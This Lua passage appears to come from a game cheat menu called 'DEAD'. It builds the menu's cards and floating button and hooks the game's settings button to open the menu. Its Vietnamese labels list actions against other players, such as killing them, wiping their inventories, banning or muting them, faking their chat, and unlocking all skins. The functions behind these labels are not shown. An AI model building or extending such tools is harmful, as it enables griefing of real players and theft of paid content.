                if child and not tolua.isnull(child) then
                    local isDEAD = false
                    if child.isDEADCard or child.isDEADFloatBtn or child.name == "DEADCard" or child.name == "DEADFloatM" or child.headerH == 26 or child.isCollapsed ~= nil then
                        isDEAD = true
                    end
                    if not isDEAD and child.getName then
                        local ok, name = pcall(function() return child:getName() end)
                        if ok and type(name) == "string" and (name == "DEADCard" or name == "DEADFloatM" or string.find(name, "DEADCard")) then
                            isDEAD = true
                        end
                    end
                    if isDEAD then
                        pcall(function() child:removeFromParent() end)
                    end
                end
            end
        end
    end)
end

local function CleanupAllDEADUI()
    if _G.DEADUI and _G.DEADUI.schedulerKey then
        pcall(function() GetInst("MiniUIScheduler"):unreg(_G.DEADUI.schedulerKey) end)
        _G.DEADUI.schedulerKey = nil
    end
    if _G.DEADUI and _G.DEADUI.floatBtn then
        if not tolua.isnull(_G.DEADUI.floatBtn) then
            pcall(function()
                _G.DEADUI.floatBtn:removeFromParent()
                _G.DEADUI.floatBtn:release()
            end)
        end
        _G.DEADUI.floatBtn = nil
    end
    if _G.DEADUI and _G.DEADUI.cards then
        for _, card in ipairs(_G.DEADUI.cards) do
            if card and not tolua.isnull(card) then
                pcall(function()
                    card:removeFromParent()
                    card:release()
                end)
            end
        end
        _G.DEADUI.cards = {}
    end
    if _G.DEAD2UI and _G.DEAD2UI.cards and _G.DEAD2UI.cards ~= (_G.DEADUI and _G.DEADUI.cards) then
        for _, card in ipairs(_G.DEAD2UI.cards) do
            if card and not tolua.isnull(card) then
                pcall(function()
                    card:removeFromParent()
                    card:release()
                end)
            end
        end
        _G.DEAD2UI.cards = {}
    end
    if GRoot and GRoot.getInstance then
        CleanupCardsInRoot(GRoot:getInstance())
    end
    local sceneMgr = GetInst and GetInst("MiniUISceneMgr")
    if sceneMgr and sceneMgr.getCurrentSceneRootNode then
        CleanupCardsInRoot(sceneMgr:getCurrentSceneRootNode())
    end
end
CleanupAllDEADUI()
_G.DEADUI = _G.DEADUI or _G.DEAD2UI or {}
_G.DEAD2UI = _G.DEADUI
local UI = _G.DEADUI
UI.cards = {}
UI.floatBtn = nil
UI.visible = false
UI.currentScale = 1.0
UI.isInitializing = false
UI.lastKnownUin = nil
rwjs = rwjs_speed or rwjs
if not jzjr then
    jzjr = function()
        ShowGameTipsWithoutFilter("#cffaa00[DEAD] Đã áp dụng Cấm vào phòng")
    end
end
function UI:CreateItemButton(parent, name, x, y, w, h, onClick)
    local btn = GComponent:create()
    btn:setSize(w, h)
    btn:setPosition(x, y)
    btn:setTouchable(true)
    local bg = GGraph:create()
    local normalColor = { r = 0.08, g = 0.09, b = 0.13, a = 0.95 }
    local borderColor = { r = 0.18, g = 0.22, b = 0.30, a = 0.6 }
    local hoverColor  = { r = 0.16, g = 0.20, b = 0.28, a = 1.0 }
    bg:drawRect(w, h, 1, borderColor, normalColor)
    btn:addChild(bg)
    local lbl = GBasicTextField:create()
    lbl:setSize(w - 20, h)
    lbl:setPosition(6, 2)
    lbl:setFontSize(10)
    lbl:setColor({ r = 230, g = 235, b = 245 })
    lbl:setText(name)
    lbl:setTouchable(false)
    pcall(function() lbl:setSingleLine(true) end)
    btn:addChild(lbl)
    local arrow = GBasicTextField:create()
    arrow:setSize(14, h)
    arrow:setPosition(w - 14, 2)
    arrow:setFontSize(10)
    arrow:setColor({ r = 120, g = 130, b = 150 })
    arrow:setText(">")
    arrow:setTouchable(false)
    btn:addChild(arrow)
    if UIEventType_TouchBegin then
        btn:addEventListener(UIEventType_TouchBegin, function()
            bg:drawRect(w, h, 1, { r = 0.3, g = 0.5, b = 0.8, a = 0.8 }, hoverColor)
        end)
    end
    if UIEventType_TouchEnd then
        btn:addEventListener(UIEventType_TouchEnd, function()
            bg:drawRect(w, h, 1, borderColor, normalColor)
        end)
    end
    btn:addEventListener(UIEventType_Click, function()
        if onClick then
            threadpool:work(function()
                local ok, err = pcall(onClick)
                if ok then
                    ShowGameTipsWithoutFilter("#c00ff00[DEAD] " .. name .. " - Đã kích hoạt")
                else
                    ShowGameTipsWithoutFilter("#cff4444[Lỗi] " .. tostring(err))
                end
            end)
        else
            ShowGameTipsWithoutFilter("#cff5555[DEAD] " .. name .. " - Không tìm thấy hàm")
        end
    end)
    parent:addChild(btn)
    return btn
end
function UI:CreateCard(cfg)
    local root = GetActiveUIRoot()
    local w = cfg.w or 180
    local headerH = 26
    local itemH = 22
    local gap = 2
    local items = cfg.items or {}
    local bodyH = #items * (itemH + gap) + 6
    local totalH = headerH + bodyH
    local card = GComponent:create()
    card:retain()
    pcall(function() card:setName("DEADCard") end)
    card.isDEADCard = true
    card.name = "DEADCard"
    card:setSize(w, totalH)
    card:setPosition(cfg.x, cfg.y)
    ApplyTopPriority(card, 999998)
    card:setTouchable(true)
    card:setDraggable(true)
    if self.currentScale and self.currentScale ~= 1.0 then
        pcall(function() card:setScale(self.currentScale, self.currentScale) end)
    end
    card:setVisible(self.visible == true)
    if root and not tolua.isnull(root) then
        root:addChild(card)
    end
    card.defaultX = cfg.x
    card.defaultY = cfg.y
    card.totalH = totalH
    card.headerH = headerH
    card.isCollapsed = false
    local cardBg = GGraph:create()
    local cardBorder = { r = 0.16, g = 0.20, b = 0.28, a = 0.75 }
    local cardFill   = { r = 0.05, g = 0.06, b = 0.08, a = 0.94 }
    cardBg:drawRect(w, totalH, 1, cardBorder, cardFill)
    card:addChild(cardBg)
    card.cardBg = cardBg
    local header = GComponent:create()
    header:setSize(w, headerH)
    header:setPosition(0, 0)
    header:setTouchable(true)
    card:addChild(header)
    local accentLine = GGraph:create()
    accentLine:drawRect(w, 2, 0, { r = 0, g = 0, b = 0, a = 0 }, cfg.accentColor)
    accentLine:setPosition(0, 0)
    header:addChild(accentLine)
    local headerBg = GGraph:create()
    headerBg:drawRect(w, headerH - 2, 0, { r = 0, g = 0, b = 0, a = 0 }, { r = 0.08, g = 0.10, b = 0.14, a = 0.98 })
    headerBg:setPosition(0, 2)
    header:addChild(headerBg)
    local titleLbl = GBasicTextField:create()
    titleLbl:setSize(w - 32, 20)
    titleLbl:setPosition(8, 4)
    titleLbl:setFontSize(11)
    titleLbl:setColor({ r = 240, g = 242, b = 248 })
    titleLbl:setText(cfg.title)
    titleLbl:setTouchable(false)
    header:addChild(titleLbl)
    local collapseBtn = GComponent:create()
    collapseBtn:setSize(20, 20)
    collapseBtn:setPosition(w - 24, 3)
    collapseBtn:setTouchable(true)
    local btnBg = GGraph:create()
    local normalBtnBorder = { r = 0.25, g = 0.30, b = 0.40, a = 0.45 }
    local normalBtnFill   = { r = 0.08, g = 0.10, b = 0.15, a = 0.85 }
    local hoverBtnBorder  = cfg.accentColor or { r = 0.40, g = 0.65, b = 0.95, a = 1.0 }
    local hoverBtnFill    = { r = 0.14, g = 0.18, b = 0.25, a = 1.0 }
    btnBg:drawRect(18, 18, 1, normalBtnBorder, normalBtnFill)
    btnBg:setPosition(1, 1)
    collapseBtn:addChild(btnBg)
    local minusBar = GGraph:create()
    local normalIconColor = { r = 0.85, g = 0.88, b = 0.95, a = 1.0 }
    minusBar:drawRect(8, 2, 0, { r = 0, g = 0, b = 0, a = 0 }, normalIconColor)
    minusBar:setPosition(6, 9)
    minusBar:setTouchable(false)
    collapseBtn:addChild(minusBar)
    local plusBar = GGraph:create()
    plusBar:drawRect(2, 8, 0, { r = 0, g = 0, b = 0, a = 0 }, normalIconColor)
    plusBar:setPosition(9, 6)
    plusBar:setTouchable(false)
    plusBar:setVisible(false)
    collapseBtn:addChild(plusBar)
    if UIEventType_RollOver and UIEventType_RollOut then
        collapseBtn:addEventListener(UIEventType_RollOver, function()
            btnBg:drawRect(18, 18, 1, hoverBtnBorder, hoverBtnFill)
            minusBar:drawRect(8, 2, 0, { r = 0, g = 0, b = 0, a = 0 }, { r = 1, g = 1, b = 1, a = 1 })
            plusBar:drawRect(2, 8, 0, { r = 0, g = 0, b = 0, a = 0 }, { r = 1, g = 1, b = 1, a = 1 })
        end)
        collapseBtn:addEventListener(UIEventType_RollOut, function()
            btnBg:drawRect(18, 18, 1, normalBtnBorder, normalBtnFill)
            minusBar:drawRect(8, 2, 0, { r = 0, g = 0, b = 0, a = 0 }, normalIconColor)
            plusBar:drawRect(2, 8, 0, { r = 0, g = 0, b = 0, a = 0 }, normalIconColor)
        end)
    end
    header:addChild(collapseBtn)
    local body = GComponent:create()
    body:setSize(w, bodyH)
    body:setPosition(0, headerH)
    body:setTouchable(true)
    card:addChild(body)
    card.body = body
    local itemW = w - 8
    for i, item in ipairs(items) do
        local iy = (i - 1) * (itemH + gap) + 4
        UI:CreateItemButton(body, item.name, 4, iy, itemW, itemH, item.func)
    end
    local lastToggleTime = 0
    local function ToggleCollapse()
        local now = os.clock()
        if now - lastToggleTime < 0.20 then return end
        lastToggleTime = now
        card.isCollapsed = not card.isCollapsed
        if card.isCollapsed then
            body:setVisible(false)
            pcall(function()
                for i = 0, body.numChildren - 1 do
                    local child = body:getChildAt(i)
                    if child then child:setVisible(false) end
                end
            end)
            plusBar:setVisible(true)
            card:setSize(w, headerH)
            cardBg:drawRect(w, headerH, 1, cardBorder, { r = 0.05, g = 0.06, b = 0.08, a = 0.96 })
        else
            body:setVisible(true)
            pcall(function()
                for i = 0, body.numChildren - 1 do
                    local child = body:getChildAt(i)
                    if child then child:setVisible(true) end
                end
            end)
            plusBar:setVisible(false)
            card:setSize(w, totalH)
            cardBg:drawRect(w, totalH, 1, cardBorder, cardFill)
        end
    end
    collapseBtn:addEventListener(UIEventType_Click, function(context)
        pcall(function()
            if context and context.stopPropagation then
                context:stopPropagation()
            end
        end)
        ToggleCollapse()
    end)
    header:addEventListener(UIEventType_Click, function()
        local now = os.clock()
        if card.isCollapsed and (now - lastToggleTime >= 0.20) then
            ToggleCollapse()
        end
    end)
    table.insert(UI.cards, card)
    return card
end
function UI:CreateDEADCard(x, y, w)
    local root = GetActiveUIRoot()
    w = w or 180
    local headerH = 26
    local totalH = 82
    local accentColor = { r = 0.50, g = 0.60, b = 0.85, a = 1.0 }
    local card = GComponent:create()
    card:retain()
    pcall(function() card:setName("DEADCard") end)
    card.isDEADCard = true
    card.name = "DEADCard"
    card:setSize(w, totalH)
    card:setPosition(x, y)
    ApplyTopPriority(card, 999998)
    card:setTouchable(true)
    card:setDraggable(true)
    if self.currentScale and self.currentScale ~= 1.0 then
        pcall(function() card:setScale(self.currentScale, self.currentScale) end)
    end
    card:setVisible(self.visible == true)
    if root and not tolua.isnull(root) then
        root:addChild(card)
    end
    card.defaultX = x
    card.defaultY = y
    card.totalH = totalH
    card.headerH = headerH
    card.isCollapsed = false
    local cardBg = GGraph:create()
    local cardBorder = { r = 0.18, g = 0.22, b = 0.32, a = 0.8 }
    local cardFill   = { r = 0.05, g = 0.06, b = 0.08, a = 0.95 }
    cardBg:drawRect(w, totalH, 1, cardBorder, cardFill)
    card:addChild(cardBg)
    card.cardBg = cardBg
    local header = GComponent:create()
    header:setSize(w, headerH)
    header:setPosition(0, 0)
    header:setTouchable(true)
    card:addChild(header)
    local headerBg = GGraph:create()
    headerBg:drawRect(w, headerH, 0, { r = 0, g = 0, b = 0, a = 0 }, { r = 0.08, g = 0.10, b = 0.15, a = 0.98 })
    header:addChild(headerBg)
    local logo = GGraph:create()
    logo:drawEllipse(18, 18, 1, { r = 0.5, g = 0.5, b = 0.6, a = 0.8 }, { r = 0.15, g = 0.18, b = 0.25, a = 1.0 })
    logo:setPosition(8, 4)
    header:addChild(logo)
    local mText = GBasicTextField:create()
    mText:setText("D")
    mText:setFontSize(10)
    mText:setColor({ r = 255, g = 255, b = 255 })
    mText:setPosition(12, 4)
    mText:setTouchable(false)
    header:addChild(mText)
    local titleLbl = GBasicTextField:create()
    titleLbl:setText("DEAD")
    titleLbl:setFontSize(12)
    titleLbl:setColor({ r = 240, g = 242, b = 248 })
    titleLbl:setPosition(32, 4)
    titleLbl:setTouchable(false)
    header:addChild(titleLbl)
    local collapseBtn = GComponent:create()
    collapseBtn:setSize(20, 20)
    collapseBtn:setPosition(w - 24, 3)
    collapseBtn:setTouchable(true)
    local btnBg = GGraph:create()
    local normalBtnBorder = { r = 0.25, g = 0.30, b = 0.40, a = 0.45 }
    local normalBtnFill   = { r = 0.08, g = 0.10, b = 0.15, a = 0.85 }
    local hoverBtnBorder  = accentColor
    local hoverBtnFill    = { r = 0.14, g = 0.18, b = 0.25, a = 1.0 }
    btnBg:drawRect(18, 18, 1, normalBtnBorder, normalBtnFill)
    btnBg:setPosition(1, 1)
    collapseBtn:addChild(btnBg)
    local minusBar = GGraph:create()
    local normalIconColor = { r = 0.85, g = 0.88, b = 0.95, a = 1.0 }
    minusBar:drawRect(8, 2, 0, { r = 0, g = 0, b = 0, a = 0 }, normalIconColor)
    minusBar:setPosition(6, 9)
    minusBar:setTouchable(false)
    collapseBtn:addChild(minusBar)
    local plusBar = GGraph:create()
    plusBar:drawRect(2, 8, 0, { r = 0, g = 0, b = 0, a = 0 }, normalIconColor)
    plusBar:setPosition(9, 6)
    plusBar:setTouchable(false)
    plusBar:setVisible(false)
    collapseBtn:addChild(plusBar)
    if UIEventType_RollOver and UIEventType_RollOut then
        collapseBtn:addEventListener(UIEventType_RollOver, function()
            btnBg:drawRect(18, 18, 1, hoverBtnBorder, hoverBtnFill)
            minusBar:drawRect(8, 2, 0, { r = 0, g = 0, b = 0, a = 0 }, { r = 1, g = 1, b = 1, a = 1 })
            plusBar:drawRect(2, 8, 0, { r = 0, g = 0, b = 0, a = 0 }, { r = 1, g = 1, b = 1, a = 1 })
        end)
        collapseBtn:addEventListener(UIEventType_RollOut, function()
            btnBg:drawRect(18, 18, 1, normalBtnBorder, normalBtnFill)
            minusBar:drawRect(8, 2, 0, { r = 0, g = 0, b = 0, a = 0 }, normalIconColor)
            plusBar:drawRect(2, 8, 0, { r = 0, g = 0, b = 0, a = 0 }, normalIconColor)
        end)
    end
    header:addChild(collapseBtn)
    local body = GComponent:create()
    body:setSize(w, totalH - headerH)
    body:setPosition(0, headerH)
    body:setTouchable(true)
    card:addChild(body)
    card.body = body
    local curY = 5
    local zoomBtnW = math.floor((w - 14) / 2)
    local zMinus = GComponent:create()
    zMinus:setSize(zoomBtnW, 23)
    zMinus:setPosition(4, curY)
    zMinus:setTouchable(true)
    local zMBg = GGraph:create()
    zMBg:drawRect(zoomBtnW, 23, 1, { r = 0.2, g = 0.25, b = 0.35, a = 0.6 }, { r = 0.10, g = 0.12, b = 0.17, a = 0.95 })
    zMinus:addChild(zMBg)
    local zMLbl = GBasicTextField:create()
    zMLbl:setText("Zoom -")
    zMLbl:setFontSize(11)
    zMLbl:setColor({ r = 220, g = 225, b = 235 })
    zMLbl:setPosition(zoomBtnW / 2 - 20, 2)
    zMLbl:setTouchable(false)
    zMinus:addChild(zMLbl)
    zMinus:addEventListener(UIEventType_Click, function()
        UI:SetZoom(-0.1)
    end)
    body:addChild(zMinus)
    local zPlus = GComponent:create()
    zPlus:setSize(zoomBtnW, 23)
    zPlus:setPosition(w / 2 + 3, curY)
    zPlus:setTouchable(true)
    local zPBg = GGraph:create()
    zPBg:drawRect(zoomBtnW, 23, 1, { r = 0.2, g = 0.25, b = 0.35, a = 0.6 }, { r = 0.10, g = 0.12, b = 0.17, a = 0.95 })
    zPlus:addChild(zPBg)
    local zPLbl = GBasicTextField:create()
    zPLbl:setText("Zoom +")
    zPLbl:setFontSize(11)
    zPLbl:setColor({ r = 220, g = 225, b = 235 })
    zPLbl:setPosition(zoomBtnW / 2 - 20, 2)
    zPLbl:setTouchable(false)
    zPlus:addChild(zPLbl)
    zPlus:addEventListener(UIEventType_Click, function()
        UI:SetZoom(0.1)
    end)
    body:addChild(zPlus)
    curY = curY + 27
    local footerLbl = GBasicTextField:create()
    footerLbl:setText("V2.5.5 * Active")
    footerLbl:setFontSize(11)
    footerLbl:setColor({ r = 80, g = 210, b = 120 })
    footerLbl:setPosition(w / 2 - 38, curY)
    footerLbl:setTouchable(false)
    body:addChild(footerLbl)
    local lastDEADToggleTime = 0
    local function ToggleDEADCollapse()
        local now = os.clock()
        if now - lastDEADToggleTime < 0.20 then return end
        lastDEADToggleTime = now
        card.isCollapsed = not card.isCollapsed
        if card.isCollapsed then
            body:setVisible(false)
            pcall(function()
                for i = 0, body.numChildren - 1 do
                    local child = body:getChildAt(i)
                    if child then child:setVisible(false) end
                end
            end)
            plusBar:setVisible(true)
            card:setSize(w, headerH)
            cardBg:drawRect(w, headerH, 1, cardBorder, { r = 0.05, g = 0.06, b = 0.08, a = 0.96 })
        else
            body:setVisible(true)
            pcall(function()
                for i = 0, body.numChildren - 1 do
                    local child = body:getChildAt(i)
                    if child then child:setVisible(true) end
                end
            end)
            plusBar:setVisible(false)
            card:setSize(w, totalH)
            cardBg:drawRect(w, totalH, 1, cardBorder, cardFill)
        end
    end
    collapseBtn:addEventListener(UIEventType_Click, function(context)
        pcall(function()
            if context and context.stopPropagation then
                context:stopPropagation()
            end
        end)
        ToggleDEADCollapse()
    end)
    header:addEventListener(UIEventType_Click, function()
        local now = os.clock()
        if card.isCollapsed and (now - lastDEADToggleTime >= 0.20) then
            ToggleDEADCollapse()
        end
    end)
    table.insert(UI.cards, card)
    return card
end
function UI:UpdateFloatButtonAppearance()
    if not self.floatBtn or tolua.isnull(self.floatBtn) then return end
    local circle = self.floatBtn.circleGraph
    if circle and not tolua.isnull(circle) then
        if self.visible then
            circle:drawEllipse(46, 46, 2, { r = 1.0, g = 0.35, b = 0.38, a = 1.0 }, { r = 0.85, g = 0.16, b = 0.20, a = 0.98 })
        else
            circle:drawEllipse(46, 46, 2, { r = 0.30, g = 0.95, b = 0.50, a = 1.0 }, { r = 0.12, g = 0.72, b = 0.34, a = 0.95 })
        end
    end
end

function UI:CreateFloatButton()
    local root = GetActiveUIRoot()
    local btn = GComponent:create()
    btn:retain()
    pcall(function() btn:setName("DEADFloatM") end)
    btn.isDEADFloatBtn = true
    btn.name = "DEADFloatM"
    btn:setSize(46, 46)
    btn:setPosition(20, 90)
    ApplyTopPriority(btn, 1000000)
    btn:setTouchable(true)
    btn:setVisible(false)--true

    local circle = GGraph:create()
    circle:setSize(46, 46)
    circle:setPosition(0, 0)
    circle:setTouchable(true)
    btn:addChild(circle)
    btn.circleGraph = circle

    local lbl = GBasicTextField:create()
    lbl:setSize(46, 46)
    lbl:setPosition(15, 10)
    lbl:setFontSize(20)
    lbl:setColor({ r = 255, g = 255, b = 255 })
    lbl:setText("D")
    lbl:setTouchable(false)
    btn:addChild(lbl)

    local disp = GetInst and GetInst("MiniUIEventDispatcher")
    if disp and disp.addEventListener and UIEventType_TouchBegin and UIEventType_TouchMove and UIEventType_TouchEnd then
        local dragging = false
        local moved = false
        local lastPos = nil
        local startPos = nil
        disp:addEventListener(circle, UIEventType_TouchBegin, function(obj, context)
            if not context or not context.getInput then return end
            local evt = context:getInput()
            if context.captureTouch then context:captureTouch() end
            if evt and evt.getPosition then
                local pos = evt:getPosition()
                lastPos = { x = pos.x, y = pos.y }
                startPos = { x = pos.x, y = pos.y }
                dragging = true
                moved = false
            end
        end)
        disp:addEventListener(circle, UIEventType_TouchMove, function(obj, context)
            if not dragging or not lastPos then return end
            if not context or not context.getInput then return end
            local evt = context:getInput()
            if evt and evt.getPosition then
                local pos = evt:getPosition()
                local cur = btn:getPosition()
                local nx = cur.x + (pos.x - lastPos.x)
                local ny = cur.y + (pos.y - lastPos.y)
                if startPos and (math.abs(pos.x - startPos.x) > 5 or math.abs(pos.y - startPos.y) > 5) then
                    moved = true
                end
                btn:setPosition(nx, ny)
                lastPos = { x = pos.x, y = pos.y }
            end
        end)
        disp:addEventListener(circle, UIEventType_TouchEnd, function(obj, context)
            if dragging then
                dragging = false
                if not moved then
                    UI:Toggle()
                end
            end
        end)
    else
        btn:setDraggable(true)
        local downPos = nil
        if UIEventType_TouchBegin then
            btn:addEventListener(UIEventType_TouchBegin, function()
                downPos = btn:getPosition()
            end)
        end
        btn:addEventListener(UIEventType_Click, function()
            local curPos = btn:getPosition()
            if downPos and curPos and (math.abs(curPos.x - downPos.x) > 5 or math.abs(curPos.y - downPos.y) > 5) then
                downPos = nil
                return
            end
            downPos = nil
            UI:Toggle()
        end)
    end

    if root and not tolua.isnull(root) then
        root:addChild(btn)
    end
    self.floatBtn = btn
    self:UpdateFloatButtonAppearance()
    return btn
end

function UI:EnsureAttached()
    local curRoot = GetActiveUIRoot()
    if not curRoot or tolua.isnull(curRoot) then return end
    if curRoot.isVisible and not curRoot:isVisible() then
        pcall(function() curRoot:setVisible(true) end)
    end

    local needReinit = (not self.floatBtn) or tolua.isnull(self.floatBtn) or (#self.cards == 0)
    if not needReinit then
        for _, card in ipairs(self.cards) do
            if not card or tolua.isnull(card) then
                needReinit = true
                break
            end
        end
    end
    if needReinit then
        self:Init(self.visible)
        return
    end

    for _, card in ipairs(self.cards) do
        if card and not tolua.isnull(card) then
            local reattached = false
            if card:getParent() ~= curRoot then
                pcall(function()
                    card:removeFromParent()
                    curRoot:addChild(card)
                end)
                reattached = true
            end
            ApplyTopPriority(card, 999998)
            card:setVisible(self.visible == true)
            if reattached and curRoot.setChildIndex then
                pcall(function()
                    local cnt = type(curRoot.numChildren) == "function" and curRoot:numChildren() or curRoot.numChildren
                    if cnt and cnt > 0 and card:getParent() == curRoot then
                        curRoot:setChildIndex(card, cnt - 1)
                    end
                end)
            end
        end
    end

    if self.floatBtn and not tolua.isnull(self.floatBtn) then
        local reattached = false
        if self.floatBtn:getParent() ~= curRoot then
            pcall(function()
                self.floatBtn:removeFromParent()
                curRoot:addChild(self.floatBtn)
            end)
            reattached = true
        end
        ApplyTopPriority(self.floatBtn, 1000000)
        self.floatBtn:setVisible(false)--true
        if reattached and curRoot.setChildIndex then
            pcall(function()
                local cnt = type(curRoot.numChildren) == "function" and curRoot:numChildren() or curRoot.numChildren
                if cnt and cnt > 0 and self.floatBtn:getParent() == curRoot then
                    curRoot:setChildIndex(self.floatBtn, cnt - 1)
                end
            end)
        end
    end
end

function UI:SetZoom(delta)
    self.currentScale = math.max(0.6, math.min(1.5, self.currentScale + delta))
    for _, card in ipairs(self.cards) do
        if card and not tolua.isnull(card) then
            pcall(function()
                card:setScale(self.currentScale, self.currentScale)
            end)
        end
    end
    ShowGameTipsWithoutFilter("#c00ffff[DEAD] Zoom: " .. math.floor(self.currentScale * 100) .. "%")
end
function UI:Toggle()
    self.visible = not self.visible
    for _, card in ipairs(self.cards) do
        if card and not tolua.isnull(card) then
            card:setVisible(self.visible)
            if self.visible then
                ApplyTopPriority(card, 999998)
            end
        end
    end
    self:UpdateFloatButtonAppearance()
    self:EnsureAttached()
    if self.visible then
        ShowGameTipsWithoutFilter("#c00ff00[DEAD] Đã HIỆN Menu")
    else
        ShowGameTipsWithoutFilter("#cff5555[DEAD] Đã ẨN Menu (Nhấn nút M hoặc Right Ctrl để mở lại)")
    end
end
function UI:ResetPositions()
    for _, card in ipairs(self.cards) do
        if card and not tolua.isnull(card) and card.defaultX and card.defaultY then
            card:setPosition(card.defaultX, card.defaultY)
        end
    end
end
function UI:Destroy()
    CleanupAllDEADUI()
    self.cards = {}
end
local function SetupSettingsMenuButton()
    if type(GameSetFrame_OnShow) == "function" and GameSetFrame_OnShow ~= _G._DEADWrapped_GameSetFrame_OnShow then
        _G._DEADOrig_GameSetFrame_OnShow = GameSetFrame_OnShow
        _G._DEADWrapped_GameSetFrame_OnShow = function(...)
            _G._DEADOrig_GameSetFrame_OnShow(...)
            local btn = getglobal and getglobal("GameSetFrameOfficialWebBtn")
            if btn then
                btn:Show()
            end
            local lbl = getglobal and getglobal("GameSetFrameOfficialWebBtnName")
            if lbl then
                lbl:SetText("Menu")
            end
        end
        GameSetFrame_OnShow = _G._DEADWrapped_GameSetFrame_OnShow
    end
    if GameSetOfficialWebBtn_OnClick ~= _G._DEADWrapped_GameSetOfficialWebBtn_OnClick then
        _G._DEADWrapped_GameSetOfficialWebBtn_OnClick = function()
            local frame = getglobal and getglobal("GameSetFrame")
            if frame then
                frame:Hide()
            end
            UI:Toggle()
            if UI.visible and ClientCurGame and ClientCurGame:isInGame() then
                ClientCurGame:setOperateUI(true)
            end
        end
        GameSetOfficialWebBtn_OnClick = _G._DEADWrapped_GameSetOfficialWebBtn_OnClick
    end
    local setFrame = getglobal and getglobal("GameSetFrame")
    if setFrame and setFrame.IsShown and setFrame:IsShown() then
        local btn = getglobal("GameSetFrameOfficialWebBtn")
        if btn then btn:Show() end
        local lbl = getglobal("GameSetFrameOfficialWebBtnName")
        if lbl then lbl:SetText("Menu") end
    end
end
function UI:Init(keepVisible)
    if self.isInitializing then return end
    self.isInitializing = true
    local targetVisible = false
    if keepVisible == true then
        targetVisible = true
    end
    local ok, err = pcall(function()
        self:Destroy()
        self.visible = targetVisible
        local cardW = 180
    self:CreateDEADCard(20, 30, cardW)
    self:CreateCard({
        title = "KHU 2 (NGƯỜI CHƠI)",
        bubbleTag = "KHU 2",
        x = 20,
        y = 122,
        w = cardW,
        accentColor = { r = 0.06, g = 0.71, b = 0.83, a = 1.0 },
        items = {
            { name = "Kích thước người chơi", func = wjdx },
            { name = "Sinh lực người chơi", func = wjsm },
            { name = "Chỉ định bay", func = zdfx },
            { name = "Sức tấn công người chơi", func = wjgjl },
            { name = "Người chơi thất bại", func = wjsb },
            { name = "Chỉ định rung camera", func = ddjt },
            { name = "Hiệu ứng người chơi", func = wjtx },
            { name = "Người chơi tử vong", func = jbwj },
            { name = "Hồi sinh hư không", func = fhxk },
            { name = "Cấm di chuyển", func = jzyd },
            { name = "Tắt quyền", func = gbqx },
            { name = "Xoay người chơi", func = wjxz },
            { name = "Giam giữ người chơi", func = tjbf },
            { name = "Xóa người chơi", func = qcwj },
            { name = "Cảnh cáo người chơi", func = jgwj },
            { name = "Chỉ định buff", func = zdbf },
        }
    })
    self:CreateCard({
        title = "KHU 1 - PHẦN 1",
        bubbleTag = "K1-1",
        x = 210,
        y = 30,
        w = cardW,
        accentColor = { r = 0.13, g = 0.77, b = 0.37, a = 1.0 },
        items = {
			{ name = "Bay", func = Fxms},
            { name = "Cấm vào phòng", func = jzjr },
            { name = "Trình mô phỏng phá bản đồ", func = ztmn },
            { name = "Chỉnh máu nhân vật", func = rwgx },
            { name = "Thay đổi bầu trời", func = gbtk },
            { name = "Không thể tấn công", func = wfgj },
            { name = "Tạo thuốc nổ", func = czzy },
            { name = "Chỉ định dịch chuyển lúc hoàng hôn", func = zdcsrl },
            { name = "Pháp chú Đại Phật", func = dffz },
            { name = "Chỉ định người chơi đi theo", func = wjgr },
            { name = "Hút cả nhóm", func = qtxr },
            { name = "Đặt điểm", func = szfs },
            { name = "Vương miện trên đầu", func = tdwg },
            { name = "Lặp xóa vật phẩm rơi", func = qcwp2 },
            { name = "Tạo BOSS", func = czgw },
            { name = "Phá khối", func = phfk },
            { name = "Tăng tốc nhân vật", func = rwjs_speed },
        }
    })
    self:CreateCard({
        title = "KHU 1 - PHẦN 2",
        bubbleTag = "K1-2",
        x = 400,
        y = 30,
        w = cardW,
        accentColor = { r = 0.10, g = 0.82, b = 0.65, a = 1.0 },
        items = {
            { name = "Xóa sạch túi đồ người chơi", func = qkwjbb },
            { name = "Buộc người chơi bò xuống", func = zdzl },
            { name = "Đổi thời tiết (nắng)", func = gbtq1 },
            { name = "Đổi thời tiết (sấm)", func = gbtq2 },
            { name = "Đổi thời tiết (tuyết)", func = gbtq3 },
            { name = "Đổi thời tiết (cát)", func = gbtq4 },
            { name = "Trọng lực bản đồ", func = dtzl },
            { name = "Cấm tấn công", func = jzgj },
            { name = "Mô phỏng phát ngôn", func = fzbr },
            { name = "Ngăn dịch chuyển", func = ycbr },
            { name = "Ngăn treo", func = fzbk },
            { name = "Tạo trứng nổ", func = czbbd },
            { name = "Động tác chờ", func = djdz },
            { name = "Nhận toàn bộ skin", func = hdqp },
            { name = "Hiệu ứng độc quyền", func = zstx },
            { name = "Danh sách đen phòng", func = fjhmd },
        }
    })
    self:CreateCard({
        title = "KHU 3 - PHẦN 1",
        bubbleTag = "K3-1",
        x = 590,
        y = 30,
        w = cardW,
        accentColor = { r = 0.23, g = 0.51, b = 0.96, a = 1.0 },
        items = {
            { name = "Lấy vật phẩm máy chủ đám mây", func = bbqw },
            { name = "Tắt mô phỏng phát ngôn", func = gbmf },
            { name = "Bảy mươi hai phép biến hóa", func = qseb },
            { name = "Dịch chuyển tức thời", func = sjyd },
            { name = "Phát ngôn màu", func = csfy },
            { name = "Chỉ định người chơi ném vật phẩm", func = dtms },
            { name = "Tạo 78", func = czjb },
            { name = "Kích thước tùy chỉnh", func = zddx },
            { name = "Thời gian trôi", func = sjls },
            { name = "Triệu hồi thú cưng", func = zhcw },
            { name = "Triệu hồi thú cưỡi", func = zhzq },
            { name = "Skin vũ khí", func = wqpf },
            { name = "Tạo nhà tù", func = czjy },
            { name = "Chỉ định theo dõi", func = zdgz },
            { name = "Chế độ trước trận", func = jqms },
            { name = "Chỉ định nhấc người", func = zdjr },
            { name = "Điều khiển di chuyển", func = kzyd },
            { name = "Người chơi tự gây sát thương", func = wjzc },
        }
    })
    self:CreateCard({
        title = "KHU 3 - PHẦN 2",
        bubbleTag = "K3-2",
        x = 780,
        y = 30,
        w = cardW,
        accentColor = { r = 0.66, g = 0.33, b = 0.97, a = 1.0 },
        items = {
            { name = "Cấm chat người chơi", func = jywj },
            { name = "Thú cưỡi nhanh", func = kjzq },
            { name = "Xóa buff", func = qcbf },
            { name = "Cày huy chương", func = sqxz },
            { name = "Thần uy giáng xuống", func = tjsw },
            { name = "Phát hiệu ứng âm thanh", func = bfyx },
            { name = "Bắn laser", func = fsjg },
            { name = "Lưu điểm hồi sinh người chơi", func = bcfhd },
            { name = "Cấp skin cho người chơi", func = gypf },
